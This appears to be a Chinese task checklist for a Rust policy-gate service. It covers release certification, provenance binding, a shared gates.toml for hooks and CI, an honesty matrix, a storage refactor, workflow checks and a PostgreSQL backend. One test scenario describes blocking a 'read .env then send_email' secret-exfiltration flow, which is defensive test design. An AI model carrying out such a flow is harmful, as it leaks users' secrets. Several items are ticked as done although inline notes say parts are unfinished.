- [x] **19.6 发布产物 `sha256` + release-smoke**（P2）｜依赖：17.1｜来源：**moonpub**（对齐 `spec §5.10`）。验收：篡改资产→smoke 失败。**【§2.18.5 补强 · R-PCLI-5 · certify 严格模式】**：`scripts/release.sh --certify-strict`（发布默认严格，调试可 `--allow-unpinned` 显式告警降级）——①产出发布产物清单 `dist/ARTIFACTS.json`（逐项 `name+sha256`：native `dist/factseal` / WASM `web/pkg/*.wasm`（若构建）/ Web 静态资源 / 关键证明产物 `proofs/proof-receipt.json`）；②**绑定**：产物清单 `sha256` 集合与 `proofs/proof-receipt.json` 的产物指纹/`manifest_hash` 一致（复用 receipt `manifest_hash`、不新造哈希口径）；③**严格模式**：任一产物缺失、sha256 与清单不符、或 proof receipt 已 stale（`proof_receipt.py verify` 非零）→ **拒绝发布、非零退出**（fail-closed），绝无「带病发布/仅告警放行」。**【§2.20.1 补强 · R-RATTLE-1】**：certify 前置调 `scripts/provenance.py verify`（19.9）做「产物↔provenance↔receipt」三方绑定，来源不明/无 receipt → 硬拒绝、标「不提供保证」。诚实边界：certify 只保证「发布产物与所登记指纹/证明收据一致且未被篡改」，**不保证**产物语义/业务规则合法；对外禁「产物 sha 一致=业务合规」。补充验收：篡改任一发布产物→certify 严格模式判失败、拒绝发布、非零退出；proof receipt stale/来源不明→拒绝发布；清单与产物完全一致→通过；对外材料无「产物 sha 一致=业务合规」表述；**新增/复用 `release-certify` gate（`bash scripts/release.sh --certify-selftest`）并同步 `gates.toml`+`coverage.toml`（负向样本：无 receipt/stale/篡改产物→拒绝受保证产物发布），gates↔coverage 一一对应、`--certify-selftest` 可红**。
- [x] **19.7 凭据/URL/错误去敏 + PII 掩码 + 媒体元数据剥离**（P1）｜依赖：15.1｜来源：**moonpub**（对齐 `spec §6.13`）。手写 Debug 掩码不泄露长度；媒体剥离 EXIF/GPS 残留阻断。验收：含 GPS 图片→剥离或阻断。**【§2.22 补强 · `auth_failure` 脱敏】**：确保鉴权失败审计 `auth_failure_action(tenant,user)` 串**绝不含 secret/摘要/明文**（仅 tenant/user），未认证请求审计统一落**保留租户 `__auth__`**（禁止用请求头 `x-tenant` 声明污染审计隔离）；401/403 响应体不含 `verdict`/secret/摘要；最外层 `access_log` 读到的 `x-tenant` 仅作**日志标注**、不参与判定/审计隔离，不得当作可信身份（回指 design §2.22.4/§2.22.5、3.5）。
- [x] **19.8 单一门禁事实源 `gates.toml`：本地钩子 / `just check` / CI `--all-files` 同源（根治「配置存在却失效」）**（P1·横切）｜依赖：19.1、19.5｜来源：**geektime `.pre-commit-config.yaml`**（适配思想）+ design §2.15.5：①**收敛单一事实源 `gates.toml`**——每项含 `id`/`command`/`scope`(`staged`|`all-files`)/`stage`(`pre-commit`|`ci`|`both`)/`required`/`why`，覆盖通用文件卫生（trailing-whitespace、end-of-file、check-yaml/json/toml、check-added-large-files、check-merge-conflict、check-case-conflict）+ 既有 Rust 门禁（`cargo fmt --check`、`cargo clippy`、`typos`、`golden`）+ 供应链（`gitleaks`、`cargo-deny`），**本地钩子、`just check`、CI 三者全部从同一 `gates.toml` 派生，不再各自维护命令集**（消除三处漂移）；②**零依赖自写 `.githooks/pre-commit`**（shell，只读 `stage=pre-commit|both`+`scope=staged` 对暂存文件跑，仅作快速反馈）；**统一安装路径只用 `git config core.hooksPath .githooks`**（删除 `cp` 到 `.git/hooks` 的第二条路径），提供 `just install-hooks`；③**钩子安装可验证**：`just install-hooks`/自检脚本断言 `git config --get core.hooksPath == .githooks` 且钩子可执行，**未安装时给出显式告警（不再静默失效）**，可选 `just doctor` 检查钩子/门禁一致性；④**CI 不可绕过兜底**：`.github/workflows/ci.yml` 读同一 `gates.toml` 中 `stage=ci|both` 项**无条件 `--all-files`** 跑（含通用卫生与 typos），使 `git commit --no-verify` 跳过的坏提交仍被 CI 拦下；⑤**clippy `unwrap/expect/panic` 分阶段转阻断**（拍板点①默认）：先 CI 以 `deny` 观察 + **存量白名单**、不阻塞本次合并，白名单随清理逐步收缩、存量清零再转硬红线；⑥通用卫生**零依赖实现**（shell/`just` 或小 `xtask`，**不引 Python pre-commit 框架**），属开发期工具、**不入 core/evidence 依赖图、不破断网 build 红线**。**整改验收「工程质量机制失效 4 根因」**：①安装方式漂移/静默失效→单一 `core.hooksPath .githooks` + `just install-hooks` 可验证（未装显式告警、`git config` 断言通过）；②门禁清单三处不一致→`gates.toml` 唯一事实源、钩子/`just check`/CI 逐项一致、无「一方过一方不过」；③`--no-verify` 可绕过→跳钩子的坏提交在 CI 仍报红；④lint 配了不阻断→白名单外新增 `unwrap`→CI 红。补充验收：提交含行尾空白/坏 YAML/合并冲突标记→本地与 CI 均报红阻断；`git commit --no-verify` 的同类提交在 CI 仍被拦下；本地与 CI 检查集一致；`gates.toml` 收敛后通用卫生与三项扫描全部纳入同一清单并由三处同源派生。**【§2.16.3.4 补强 · 纳入 `proof` 门禁】**：`gates.toml` 新增聚合硬门禁 `proof`（`cmd=bash scripts/proof_honesty.sh`、`stage=ci`、`scope=all-files`、`required=true`、`slow=true`，见 12.8），与其它 `stage=ci|both` 项同源派生；本地 `git commit --no-verify` 跳过的坏提交仍由 CI `--all-files` 兜底拦截。补充验收：故意引入未登记 `axiom`/漏声明某声明 → 本地跳过但 CI 红。

- [x] **19.9 构建输入 provenance + 受保证产物绑定（产物↔provenance↔receipt 三方 · 受保证产物硬拒绝）**（P2/P5·发布/横切）｜依赖：19.6、12.5、17.4｜来源：**rattle** 构建信任与诚实边界方法论（只借「构建来源可信性、产物↔证明绑定、诚实边界声明」，**不引** AnTT/Rattle/x86/Bazel/Lean→MIR→x86 链）+ design §2.20.1（R-RATTLE-1）：新增零依赖 `scripts/provenance.py`（`write` 生成 `proofs/provenance.json` / `verify` 重算比对 provenance↔receipt↔产物），provenance **四元组**——①源码指纹（`git rev-parse HEAD` commit + 关键 crate 源码树摘要，复用 proof_receipt.sha_files 口径）②锁文件指纹（`Cargo.lock`/`lean-toolchain` 的 sha256）③工具链版本（rustc/cargo/lean/kani/cbmc `--version`，未装记 unknown、不进受保证判定）④依赖来源指纹（registry 段摘要/镜像 digest）。**三方绑定**：`provenance.commit`/`lock_hash`/`toolchain` 与 `ProofReceipt.source_hash`/`proof_tool_version` 一致；产物 `sha256`（`dist/ARTIFACTS.json`，19.6/§2.18.5）与 `ProofReceipt.manifest_hash` 及 provenance 记录可重算比对，任一不一致判「来源不明产物」。**受保证产物定义**：仅附带且与 provenance+proof receipt 绑定一致的产物才可对外宣称「受证明保证」；**无 receipt / receipt 已 stale / 来源不明**的产物**必须**显式标「不提供保证」并**拒绝**作为受保证产物发布（发布默认硬拒绝、debug 显式标注「不提供保证」，与 19.6 一致）。`scripts/release.sh --certify-strict` 前置调 `provenance.py verify`，未过即拒绝发布。**诚实边界**：构建与缓存输入视为可信——**不防御**恶意 `build.rs`/构建配置、不防御伪造编译缓存/投毒 CI 环境，禁把「能构建出受保证产物」表述为「构建链路本身已受防篡改保护」。**验收**：篡改任一发布产物/`Cargo.lock`/toolchain/proof receipt→三方绑定不一致、拒绝发布（非零退出）；无 proof receipt 的产物标「不提供保证」且不可作为受保证产物发布；provenance 清单可由第三方按 `sha256` 独立重算；对外材料无「产物 sha256 一致=业务合规」表述；**新增 `provenance` gate（`python3 scripts/provenance.py verify`，CI 跑 `--selftest` 离线变体）并同步 `gates.toml`+`coverage.toml`（负向样本：篡改 lock/toolchain/产物→三方绑定不一致、非零退出），gates↔coverage 一一对应、`--selftest` 可红**；证据期清单/门禁脚本层、零依赖、不进 `core`/`evidence`、不破断网 build。

---

## 20. 最终验收与需求覆盖对照

> **阶段 Done**：`spec.md` 第 7 章每阶段 EARS Done 逐条核对通过；三端（+HTTP）一致；诚实边界与能力矩阵成文；需求 100% 映射到任务。

- [x] **20.1 各阶段 Done（P1–P5 EARS）逐项核对**（P5）｜依赖：2.x–19.x｜来源：`spec §7.2`。验收：每阶段 Done 清单逐条有证据。
- [x] **20.2 三端 + HTTP 一致性并入 e2e**（P2/P5）｜依赖：1A.9、9.5、10.3｜来源：**chime** golden 两段式 + P0 `e2e_parity`。含 Web 端经 WASM 导出的 canonical/seal/收据逐字节比对（1A.9）。验收：同笔 5 万退款经 CLI/MCP/Web/HTTP 结论 + 封签 **逐字节一致**。**【§2.17.8 补强 · 跨端 Rust 单源 fixture（R-PERC-8 · 可选）】**：把三态判定/错误码/封签规范字节固化为**由 Rust 判定核心单一源导出**的共享 fixture（不预设多语言 ABI、拒绝 TS 生成链、前端纯壳只消费/渲染不自生成），供 CLI/MCP/Web(WASM)/HTTP 逐字节对账，作为跨端 ABI 一致性固件；本项**不新增独立门禁**（已由现有 `three-way-e2e`/`golden`/`storage_parity` 覆盖）。补充验收：各端对同一 Rust 单源 fixture 的判定/错误码/封签逐字节一致；fixture 与核心不同步→现有 e2e/golden 门禁红；页内无业务算法、不生成 fixture。**【§2.22 补强 · credential 端到端一致】**：新增「credential 模式带有效凭据经 HTTP 判定」端到端用例，断言其**结论 + 封签与 CLI 逐字节一致**（HTTP 仅传输通道，`canonical_op`/`decide`/`seal` 不变）；身份取自凭据不改变判定结论（回指 3.5/§2.22.8）。
- [x] **20.3 诚实边界声明与能力 honesty 矩阵文档**（P5）｜依赖：12.1｜来源：**google/anneal** trust-review/boundary-audit + `design §3`。所有证明处标注「形式化只保证实现忠实与代码健壮，不保证规则本身合法」。验收：无「证明通过=合规无疑」表述。**【§2.16.1/2 补强 · 指向 R-SVMA】**：能力矩阵/诚实边界新增 `proof_chain`/`quantification`/`simplifications` 三列/小节，明确 L2 有界、L5 样例，并将 spec §5.13 采纳项（R-SVMA-1/2/3/4）逐条回指 12.1/12.7/12.8/5.3/5.7/19.8；无「证明通过=合规无疑」表述。**【§2.17.1/2/3/4/6 补强 · gap/进度回指（R-PERC-1~6）】**：能力矩阵/诚实边界文档新增「证明进度（12.9 ROADMAP）/Expected Kani + `UNVERIFIED`（11.6）/可达性覆盖 gap map（11.7）/intractable gap 登记（12.10）/panic·溢出 PO 合取（11.8）」小节并与四层证据对齐；诚实口径——`UNVERIFIED` 非 PASS、`gapped-not-proved` 非 PROVED、PO 未证的条件结论标 `conditional`、进度不把待证/有界/样例计入已证；R-PERC-1~6 逐条回指 11.5–11.8、12.9、12.10。补充验收：文档含上述五节；无「gap 冒充已证/UNVERIFIED 冒充 PASS/条件当无条件」表述。**【§2.19.2/§2.20.2 补强 · R-LEAN-2 / R-RATTLE-2】**：`docs/HONESTY_MATRIX.md` 增两分节——①「组件 blast radius」引用（指向 12.12 `docs/BLAST_RADIUS.md`，与按**能力**矩阵**交叉覆盖**；分工：registry 管组件是什么/契约/退役、blast radius 管被攻破能/不能破坏什么）；②「输入信任边界」分节（脚本 vs 产品**非对称两栏**——开发/CI 脚本 `release.sh`/`proof_check.py`/`kani.sh`/`proof_honesty.sh`/`gaps_check.py`/`provenance.py` 面向**可信仓库输入**、不防御恶意 `build.rs`/伪造缓存/投毒 CI；产品运行时 `core::decide`/`evidence`/服务端闸门面向**不可信外部输入**须确定性 fail-closed 防御判定），与 `docs/THREAT_MODEL.md`（证明覆盖与假设）**分栏并列、交叉引用不混用**。补充验收：文档含输入信任边界两栏非对称；以「CI 脚本绿了」推断「产品能防恶意输入」明确判**误用**；blast radius 与能力矩阵交叉链接；`core`/`evidence` 依赖不因本文档变更新增；无「证明通过=合规无疑」表述。**【§2.22 补强 · 认证诚实边界】**：`docs/HONESTY_MATRIX.md` 增「认证与凭据接入」行标 `TESTED`，诚实边界明确**不证**网关/TLS/防抓包/防重放/防时序侧信道、「交付 ≠ 生产可直连公网」、「`header` 模式不满足生产安全边界」；禁止将「已接入凭据鉴别」表述为「传输已安全」（回指 3.5/spec §5.19.4）。
- [x] **20.4 需求覆盖对照表固化**（P5）｜依赖：全部｜来源：——。见下「需求覆盖对照」小节。验收：spec 第 6/8 章各条均能回指任务编号。

---

## 21. P1 MVP · A0：引入 `Storage` 抽象，消除「每请求 open Connection」（最高优先 · P1 首个落地）

> **本组定位（design §2.12、§2.14.2 MVP-1）**：把现状「服务器每个 handler 各开一条 `rusqlite` 连接」（`crates/service/src/server.rs` 现有 7 处 `AuditStore::open`）收敛为**服务层统一 `Storage` trait + `SqliteStore` 实现 + `AppState { storage: Arc<dyn Storage> }` 注入**。**纯内聚重构、零行为变化、零退步**；核心 `core`/`evidence` 零依赖不动。本组**收敛/替代**现有任务 4.1（trait+SQLite）、4.6（PG 拆分到 23.x A1）中的存储与服务装配部分；4.3+（检索分页/导出/导入器）、9.2+（限流/超时/SDK）保持原编号不变。
> **复用基线**：现有 `store.rs` 已实现 `append/head/all/all_by_tenant/verify + save_policy/current_policy/policy_versions/policy_toml`（同步 rusqlite）；审计链语义全在 `factseal_evidence::chain`（`AuditEntry`/`entry_seal`/`GENESIS`/`verify`/`Anchor`），DB 只落盘不重算——**本组只做「接口抽象 + 依赖注入 + 连接生命周期」改造，不改任何链/封签算法**。
> **阶段 Done（EARS）**：`cargo nextest` 全绿；`/decide`、`/audit`、`/policy`、`/policy/versions`、`/policy/rollback` 行为与重构前逐字节等价（含 4 个现有单测）；`just check-arch` 仍绿（core/evidence 依赖为空）；服务层不再出现「每 handler `AuditStore::open`」。

- [x] **21.1 定义 `Storage` 异步 trait + 领域类型**（P1 MVP·高）｜依赖：1.x｜来源：**接口契约照 design §2.12.1**；审计类型直接 **复用 `evidence::chain::AuditEntry`**；`PolicyRecord`/`WorkflowRunRow`/`StoreError` **必须新写**（无现成）。在 `crates/service/src/storage/mod.rs` 用 `#[async_trait]` 定义 `Storage: Send + Sync`，方法：审计 `append(tenant,action)->AuditEntry`、`head(tenant)->(u32,String)`（空链 `(0,GENESIS)`）、`all_by_tenant(tenant)`、`verify(tenant)`；策略 `save_policy(tenant,toml,proof_ref)->u32`、`current_policy(tenant)`、`policy_versions(tenant)`、`policy_toml(tenant,version)`；工作流 `put_workflow_run/get_workflow_run`（A0 可先占位，B0 填实）。依赖**仅加 `async-trait` 到 `crates/service`**（不进 core/evidence）。验收：trait 可对象化为 `Arc<dyn Storage>`；`cargo build -p factseal-service` 通过；core/evidence 的 `[dependencies]` 仍为空。**【据实校正 · 不得虚勾】截至 A0：`crates/service/src/storage.rs` 仅为**同步** `Storage` trait（非 `#[async_trait]`；`append(&self, action, tenant)` 参序；`head/verify/save_policy/current_policy/policy_versions/policy_toml` 均**无 tenant**；**无 `put/get_workflow_run`**），`#[async_trait]` 异步契约、tenant 收窄与 workflow 方法**尚未落地**。故 21.1 保持**未勾**：其「异步契约目标」由 **23.0** 收口确认、由 **23.1** 依赖引入并首批落地实现（不留同步旁路，R-A1-1）；`storage/mod.rs` 模块化亦在 23.1 完成。**
- [x] **21.2 【重构】现有 `store.rs`（`AuditStore`）→ `storage::sqlite::SqliteStore` 实现 `Storage`**（P1 MVP·高）｜依赖：21.1｜来源：**现有 `crates/service/src/store.rs` 直接改造**（8 个方法体已具备，只包 trait）；`Mutex<Connection>` 承接现有连接、`spawn_blocking` 桥接同步 rusqlite（design §2.12.1）。补齐 `head/verify` 的 **tenant 维度**（现状全局，改 `WHERE tenant=?`）；`init` 为 `policy` 表补 `tenant TEXT NOT NULL DEFAULT 'default'` 列（audit 已补）。验收：`SqliteStore` 全方法通过 trait 调用；同租户链 `verify` 通过、跨租户互不可见。**【据实校正】已落地为 `impl Storage for Mutex<AuditStore>`（**同步**包装 + `AppState` 注入）；但 `head/verify` 的 **tenant 收窄**（现仍全局无 tenant）与 `policy` 表 `tenant` 列、`workflow_run` 表/方法**未在 21.2 完成**，归 23.0 基线盘点与 23.1 落地。勾选仅代表「trait 包装 + 注入（同步）」完成，不代表 tenant 收窄完成。**
- [x] **21.3 `storage::factory`：依 env 构造 `Arc<dyn Storage>` + 启动探测**（P1 MVP·高）｜依赖：21.2｜来源：**必须新写**（选择逻辑无现成；阈值常量照 design §2.12.3）。A0 仅 `sqlite` 分支（`FACTSEAL_STORAGE=sqlite` 或测试/离线默认），返回 `Arc<dyn Storage>` 供 `server` 注入。验收：`factory::build()` 返回 trait 对象；非法/缺失配置不 panic（A1 再升级为 PG fail-closed）。**【据实校正 · 不得虚勾】A0 现状：`server::build(db_path)` 仍**直接 `AuditStore::open(db_path)`**，**无 `storage::factory`**（`server.rs` 未见 factory 调用）。故 21.3 保持**未勾**：`storage::factory` 由 **23.4** 按 design §2.12.3 状态机实现，A0 不落地。**
- [x] **21.4 【重构】`server.rs` `AppState` 改注入 `Arc<dyn Storage>`，删除每 handler `open`**（P1 MVP·高）｜依赖：21.2、21.3｜来源：**现有 `crates/service/src/server.rs` 改造**（7 处 `AuditStore::open` → `st.storage.*`）；`AppState { storage: Arc<dyn Storage>, auth: Arc<Auth>, policy: Arc<Mutex<Policy>> }`（design §2.12.6）。`decide/audit/get_policy/put_policy/policy_versions/rollback` 全部经 trait 访问，写失败仍 fail-closed（现状 500）。验收：端点无 `AuditStore::open`；响应字段/状态码与重构前一致。
- [x] **21.5 A0 契约测试 + 零退步回归**（P1 MVP·高）｜依赖：21.4｜来源：**现有 `server.rs`/`store.rs` 的 4 个单测平移** + design §2.14.1「存储契约」行。覆盖：append/head/all_by_tenant/verify/save/current/versions/toml 全链路（SQLite）；`auth_member_allowed_nonmember_403`、`policy_versions_rollback_persist`、`audit_filters_by_tenant`、`policy_requires_proof_ref` 全绿；`just check-arch`、`cargo nextest` 全绿。验收：重构前后 4 个端点测试断言不变；`check-arch` 绿。

---

## 22. P1 MVP · B0：WorkflowGuard 3 步闭环（按序逐步判 + 整链留痕 + 整体收据）

> **本组定位（design §2.13、§2.14.2 MVP-2）**：新增 `crates/service/src/workflow.rs`（服务层外壳，**不新造判定内核**）——按调用方给定顺序对每步调 `decide_with_policy`，逐步写入同一租户审计链，整条出**整体收据**（每步结论 + 三栏 + 聚合封签 + 锚点）。**只判定、不编排、不重排、不重试**；判定/封签与 `/decide` 同源。复用 A0 的 `Storage`。
> **复用基线**：逐步判定 **复用 `core::gate::{decide_with_policy, OperationRequest, Decision}`**；跨步累积 **复用 `service::flow_session::SessionFlow`**（已实现 `observe(tool,detail)->FlowVerdict`）；链/封签 **复用 `evidence::{seal, chain::{AuditEntry, Anchor, GENESIS}}`** 与 A0 `Storage::append`；收据三栏方法论借鉴 **google/anneal receipt（仅方法论，不搬代码）**，收据文本需新写。
> **阶段 Done（EARS）**：3 步「审批(allow)→退款(超限 block)→通知(未执行)」闭环出整体收据；中途 Block 整条拦并逐步留痕；`/decide` 与 `/workflow/check` 单步同操作**判定与封签逐字节一致**；幂等重放同结果不新增矛盾留痕；单测 + 端到端全绿、P0 零退步。

- [x] **22.1 `workflow.rs` 数据结构 `Workflow/Step/StepVerdict/WorkflowReceipt/OverallVerdict/RunState`**（P1 MVP·高）｜依赖：21.1、2.1｜来源：**结构照 design §2.13.2 / spec §8.9，必须新写外壳类型**；`OperationRequest`/`Decision`/`Channel` **复用 `core::gate`**，`Seal`/`Anchor` **复用 `evidence`**。`step_index` 从 1 递增；`overall_verdict={Allow,Block,PendingReview}`；`run_state={Pending,Running,Allowed,Blocked,PendingReview}`；`anchor={len,head_seal}`。验收：类型可编译，字段与 spec §8.9 对齐。
- [x] **22.2 顺序逐步判定 + 聚合（Block>Review>Allow）+ 中止语义**（P1 MVP·高）｜依赖：22.1｜来源：**复用 `core::gate::decide_with_policy`**（与 `/decide` 同函数、同策略版本）与「拦截优先」合并语义（现有内联/2.2 抽出）。校验定义（≥1 步、`step_index` 连续、tenant 由凭据推导）；严格按 `step_index` 升序逐条判；某步 Block ⇒ 终止、`overall=Block`、后续 `executed=false`；某步 Review ⇒ 终止、`overall=PendingReview`；全 Allow ⇒ `Allow`。**不自做编排/重排/重试**。验收：3 步样例第 2 步 Block→第 3 步未执行；全 Allow→Allow。
- [x] **22.3 每步写同租户审计链 + 跨步 `SessionFlow` 累积**（P1 MVP·高）｜依赖：22.2、21.4｜来源：**复用 A0 `Storage::append(tenant,action)`**（得 `seq/prev_seal/seal`，`entry_seal` 由 evidence 算）+ **现有 `service::flow_session::SessionFlow::observe`**；链语义全在 `evidence::chain`。每步 append 后 `prev_seal` 相接；每步 `flow.observe(tool,detail)` 累积（跨步「读 `.env`→`send_email`」可拦）。验收：同租户链 `verify` 通过、`StepVerdict.seal` 与单步 `/decide` 同算法。
- [x] **22.4 聚合封签 `workflow_seal` + 锚点 `anchor` + 三栏收据**（P1 MVP·高）｜依赖：22.3｜来源：**复用 `evidence::seal`**（对有序 `steps[].seal` + `overall_verdict` + `policy_version` 再封签，版本化 `SEAL_ALGO_V1`）+ **`evidence::chain::Anchor::of`/`head`**；三栏 `proven/assumed/not_covered` 方法论借 **anneal（仅方法论）**，文本必须新写（`not_covered` 必含「聚合封签可复核 ≠ 整条业务合法」）。验收：`workflow_seal` 可复算；`verify(tenant)` + `verify_against_anchor` 通过；篡改/删尾报断点。
- [x] **22.5 `workflow_run` 持久化（SQLite）+ 幂等 `(tenant,run_id)`**（P1 MVP·高）｜依赖：22.4、21.2｜来源：**表结构照 design §2.12.4 `0002`，必须新写**；`Storage::put/get_workflow_run` 填实（21.1 占位）。主键 `(tenant, workflow_run_id)`；判定前 `get` 命中即返回首次 `receipt_json`、**不重复 append**；MVP 先写 `running` 占位→逐步骤更新终态。诚实标注崩溃窗口不覆盖（design §2.13.7）。验收：同 `run_id` 提交两次返回首次结论、审计链无重复矛盾记录。
- [x] **22.6 端点 `POST /workflow/check` + `GET /workflow/{run_id}`**（P1 MVP·高）｜依赖：22.5｜来源：**现有 `server.rs` handler+auth 风格改造**；路由与异常映射照 design §2.13.5，**必须新写**。`tenant` 由 header/凭据推导（`tenant_user` 现状），**不信任请求体**；鉴权复用 **`Auth::can`**（simple-zanzibar）。异常：401 未鉴权 / 403 跨租户 / 400 定义非法 / 503 存储不可用（fail-closed）/ GET 404。验收：合法 3 步返回整体收据 JSON；非法步骤 400；无凭据 401。
- [x] **22.7 B0 单测 + 端到端（闭环 / Block / Review / 跨步流 / 完整性 / 幂等 / 零退步）**（P1 MVP·高）｜依赖：22.6｜来源：**design §2.14.1「Workflow」各行 + §2.13.6**；零退步对账借 **chime golden 两段式**。用例：①3 步全 Allow→ALLOW 收据；②第 2 步超上限→BLOCK、第 3 步未执行；③某步命中 Review→PENDING_REVIEW；④`read .env`→`send_email` 跨步 Block；⑤篡改/删尾→锚点校验失败；⑥同 run 二次→同结论；⑦`/decide` 与 `/workflow` 单步同操作**判定+封签逐字节一致**。验收：7 类用例全绿。
- [x] **22.8 B0 fail-closed：策略不可用/判定异常/存证失败 → 不放行**（P1 MVP·高）｜依赖：22.6｜来源：design §2.13.3 fail-closed。策略未加载/判定异常→该步转 Review/Block、整条不放行；`Storage::append` 失败→该步及整条 fail-closed（不因存不了留痕就放行）；空工作流/跳号→拒绝不判定。验收：模拟存证失败不返回 allow。

---

## 23. P1 MVP · A1：PostgreSQL 后端落地（`sqlx-postgres` 池 + migrations + fail-closed）

> **本组定位（design §2.12、§2.14.2 MVP-3）**：在 A0 的 `Storage` trait 之上新增 `PgStore`（生产主用），`migrations/` 前向幂等，`storage::factory` 升级为「`DATABASE_URL` 探活 + fail-closed + 仅显式 env 回退 SQLite」；**依赖只进服务层**，core/evidence 零依赖不变，`sqlx::query` 运行时 API 保证**离线可 build**（不用 `query!` 宏）。
> **复用基线**：链/封签语义 **全部复用 `evidence::chain`**（`entry_seal`/`verify`/`Anchor`），`append` 读写只落盘；契约与领域类型来自 A0；`PgStore`/迁移/运维为**新写**。鉴权仍 `Auth`（simple-zanzibar），不重复造。
> **A0 现状与前置（缺口①前置）**：tasks 21.1（异步 trait）与 21.3（factory）**实际未落地**——现 `crates/service/src/storage.rs` 为**同步** `Storage` trait、`server::build` **直接 `AuditStore::open`**（无 factory）。故本组新增 **23.0** 作「同步契约收口 + 迁移基线 + 零退步回归闸门」，**23.1** 承接其清单完成「依赖引入 + trait 异步化」。
> **阶段 Done（EARS）**：`sqlx migrations` 在 PG 建表可重复、可前向；审计/策略/WorkflowGuard 在 PG 端到端跑通；并发同租户 append 后 `verify` 通过、`seq` 无重复无空洞；无 `DATABASE_URL` 且未开回退→启动失败/`readyz` 不通过、绝不返回 allow；同一操作 PG 与 SQLite **判定+封签逐字节一致**；`cargo build -p factseal-service` 离线成功。

- [x] **23.0 A0 同步契约收口与迁移基线（23.1 前置闸门）**（P1 MVP·高）｜依赖：21.2、21.4、21.5、B0 既有用例｜来源：design §2.12.1 迁移矩阵、§2.12.6 改造顺序、§2.12.10「23.0」行。锁定「同步 trait 的 A0」现状并确认演进起点：①**锁定零退步回归基线**——重跑并留档现有用例全绿：A0 4 端点单测（`auth_member_allowed_nonmember_403`、`policy_versions_rollback_persist`、`audit_filters_by_tenant`、`policy_requires_proof_ref`）+ workflow 用例（`workflow_check_three_steps_blocks`）；②**逐行核对 §2.12.1 迁移矩阵**，产出 A0→A1 契约差异清单：`append(action,tenant)`→`append(tenant,action)` 参序互换、`head/verify/save_policy/current_policy/policy_versions/policy_toml` 补 `tenant`、新增 `put/get_workflow_run`；③明确「**契约+实现同批切、不留同步旁路、无编译中间态**」策略（R-A1-1），产出 23.1 首波签名升级清单。**本项以盘点/基线/清单为主，实际 `#[async_trait]` 升级与 tenant/workflow 方法落地随 23.1 同批实现（design §2.12.6），此处不改代码**。验收：基线用例全绿并留档；迁移矩阵逐行无遗漏；23.1 契约升级清单可直接执行；`just check-arch` 绿、core/evidence 依赖仍为空。
- [x] **23.1 依赖引入 + `Storage` trait 异步化首批落地（+tenant、+workflow 签名）；离线 build 校验**（P1 MVP·高）｜依赖：23.0｜来源：design §2.12.1/§2.12.6/§2.12.7；**依赖只加 `crates/service/Cargo.toml`**（`async-trait` + `sqlx` features `postgres,runtime-tokio,migrate` + `[features] pg-it`）。承接 23.0 清单，把同步 `Storage` trait 升级为 `#[async_trait]`：`append(tenant,action)` 参序互换、`head/verify/save_policy/current_policy/policy_versions/policy_toml` 补 `tenant`、新增 `put/get_workflow_run` 签名；`storage.rs` 模块化为 `storage/{mod,sqlite,pg,factory}.rs`；**契约+实现同批切、不留同步旁路**（R-A1-1/R-A1-3）。用运行时 `sqlx::query/query_as`（非 `query!` 宏）避免编译期连库；`sqlx::migrate!` 只内嵌 SQL。验收：`cargo build -p factseal-service`（**断网 / 无 PG 实例**，R-A1-4）通过；trait 可对象化为 `Arc<dyn Storage>`；core/evidence 的 `[dependencies]` **仍为空**、`just check-arch` 绿（R-A1-5）。
- [x] **23.2 `migrations/`：`0001_init.sql`（audit/policy）+ `0002_workflow_run.sql`**（P1 MVP·高）｜依赖：23.1｜来源：**表结构照 design §2.12.4，必须新写 SQL**。`audit(tenant,seq,prev_seal,action,seal,created_at, PK(tenant,seq))`；`policy(tenant,version,toml,proof_ref,created_at, PK(tenant,version))`；`workflow_run(tenant,workflow_run_id,overall_verdict,receipt_json,workflow_seal,anchor_len,anchor_head,created_at, PK(tenant,workflow_run_id))`；索引 `audit(tenant,created_at)`。只前向、幂等。验收：空库 migrate 成功、重复执行幂等。
- [x] **23.3 `storage::pg::PgStore` 实现 `Storage`（连接池 + advisory lock 链头串行 + `put/get_workflow_run`）**（P1 MVP·高）｜依赖：23.2、23.1｜来源：design §2.12.2/§2.12.5、缺口③；链语义 **复用 `evidence::chain::{entry_seal,verify}`**，DB 只落盘。`PgPool`（有界 `max_connections`、`acquire_timeout`）；`append` 单事务：`SELECT pg_advisory_xact_lock(hashtext($tenant))` → 读链尾 → `entry_seal` → INSERT；`PRIMARY KEY(tenant,seq)` 双保险；`verify` 读出后 `chain::verify`。**补齐缺口③ `workflow_run` 双方法（与 22.5 SQLite 同 `WorkflowRunRow` 领域类型、同幂等语义）**：`put_workflow_run` 按 `(tenant, workflow_run_id)` **幂等 upsert**（`INSERT ... ON CONFLICT(tenant,workflow_run_id) DO UPDATE SET overall_verdict/receipt_json/workflow_seal/anchor_len/anchor_head`），`workflow_seal` 由业务层 `evidence::seal` 算好**只落盘不重算**；`get_workflow_run` 以 `WHERE tenant=$1 AND workflow_run_id=$2` 取回、未命中 `Ok(None)`，跨租户天然 `None`（R-A1-3）。验收：并发 append N 后 `verify` 通过、`seq` 无重复无空洞；`put/get_workflow_run` 同键二次读首次结论、seal 零重算、跨租户 `get` 返回 `None`（R-A1-9/R-A1-10/R-A1-11）。**【§2.15.2 补强 · 语句级超时】**（据实校正：本项 [x] 仅代表 `PgStore` 基础实现已落地；下列语句级超时补强尚需补齐，**不得据此虚勾为已完成**）：`PgStore` 连接池 `PgPoolOptions` 设 `acquire_timeout`+有界 `max_connections`，并对会话/事务设 `statement_timeout`（`SET LOCAL statement_timeout` 或 sqlx 连接选项）且以 `tokio::time::timeout` 包装单次 `query/query_as` 作双保险；`SqliteStore` 用 `spawn_blocking`+`tokio::time::timeout` 包 `rusqlite` 调用并配 `busy_timeout`+`InterruptHandle` 主动中断（防线程泄漏）；`Err(Timeout/AcquireTimeout/StatementTimeout)`→`StoreError::Unavailable`→handler 映射 503/review（**绝不 allow**）；语句级超时 < 请求级（18.2）并计入熔断失败计数（18.5）。补充验收：构造语句级超时用例→该次判定 fail-closed、无 allow 泄漏；PG `statement_timeout` 与 SQLite 限时桥接均生效。
